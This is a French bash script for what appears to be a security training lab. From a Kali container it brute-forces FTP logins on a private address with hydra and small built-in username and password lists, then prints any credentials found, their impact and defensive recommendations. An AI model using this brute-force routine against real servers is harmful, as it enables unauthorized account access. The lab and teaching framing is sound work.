#!/bin/bash
# Scénario d'attaque 2 : Brute force FTP
# À exécuter depuis le conteneur Kali-Attacker

echo "=============================================="
echo "  SCÉNARIO 2 : BRUTE FORCE FTP (HYDRA)"
echo "=============================================="
echo ""
echo "Objectif : Tenter de deviner le mot de passe FTP"
echo "Outil : hydra"
echo "Cible : Serveur FTP (10.0.30.30)"
echo ""

# Créer un répertoire pour les résultats
RESULTS_DIR="/root/attacks/results"
mkdir -p $RESULTS_DIR
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
OUTPUT_FILE="$RESULTS_DIR/ftp_bruteforce_$TIMESTAMP.txt"

echo "Résultats seront sauvegardés dans : $OUTPUT_FILE"
echo ""

# Créer une liste d'utilisateurs potentiels
echo "[1/3] Création de la liste d'utilisateurs..."
cat > /tmp/users.txt <<EOF
root
admin
ftpuser
user
ftp
test
EOF
echo "  - Liste créée : /tmp/users.txt"
echo ""

# Créer une petite liste de mots de passe communs
echo "[2/3] Création de la liste de mots de passe..."
cat > /tmp/passwords.txt <<EOF
password
123456
admin
root
ftppass
test123
pass123
letmein
EOF
echo "  - Liste créée : /tmp/passwords.txt"
echo ""

# Lancer l'attaque par force brute
echo "[3/3] Lancement de l'attaque par force brute..."
echo "  (Cette opération peut prendre quelques minutes)"
echo ""

hydra -L /tmp/users.txt -P /tmp/passwords.txt ftp://10.0.30.30 -t 4 -V | tee $OUTPUT_FILE

echo ""
echo "=============================================="
echo "  RÉSULTAT DU SCÉNARIO 2"
echo "=============================================="
echo ""

# Vérifier si des credentials ont été trouvés
if grep -q "login:" $OUTPUT_FILE; then
    echo "✓ SUCCÈS : Des identifiants ont été découverts !"
    echo ""
    grep "login:" $OUTPUT_FILE
    echo ""
    echo "IMPACT :"
    echo "  - Accès non autorisé au serveur FTP"
    echo "  - Lecture/écriture de fichiers sensibles possible"
    echo "  - Potentiel d'upload de fichiers malveillants"
else
    echo "✗ ÉCHEC : Aucun identifiant trouvé avec cette liste"
    echo ""
    echo "NOTE : L'attaque pourrait réussir avec :"
    echo "  - Une liste de mots de passe plus complète"
    echo "  - Plus de temps d'exécution"
    echo "  - Des informations sur les conventions de nommage"
fi

echo ""
echo "Fichier de résultats : $OUTPUT_FILE"
echo ""
echo "RECOMMANDATIONS DE SÉCURITÉ :"
echo "  - Implémenter un système de verrouillage après X tentatives"
echo "  - Utiliser des mots de passe forts (>12 caractères)"
echo "  - Activer l'authentification par clé plutôt que par mot de passe"
echo "  - Surveiller les logs pour détecter les tentatives de brute force"
echo "  - Implémenter fail2ban ou un système similaire"
echo "=============================================="

# Nettoyer
rm -f /tmp/users.txt /tmp/passwords.txt
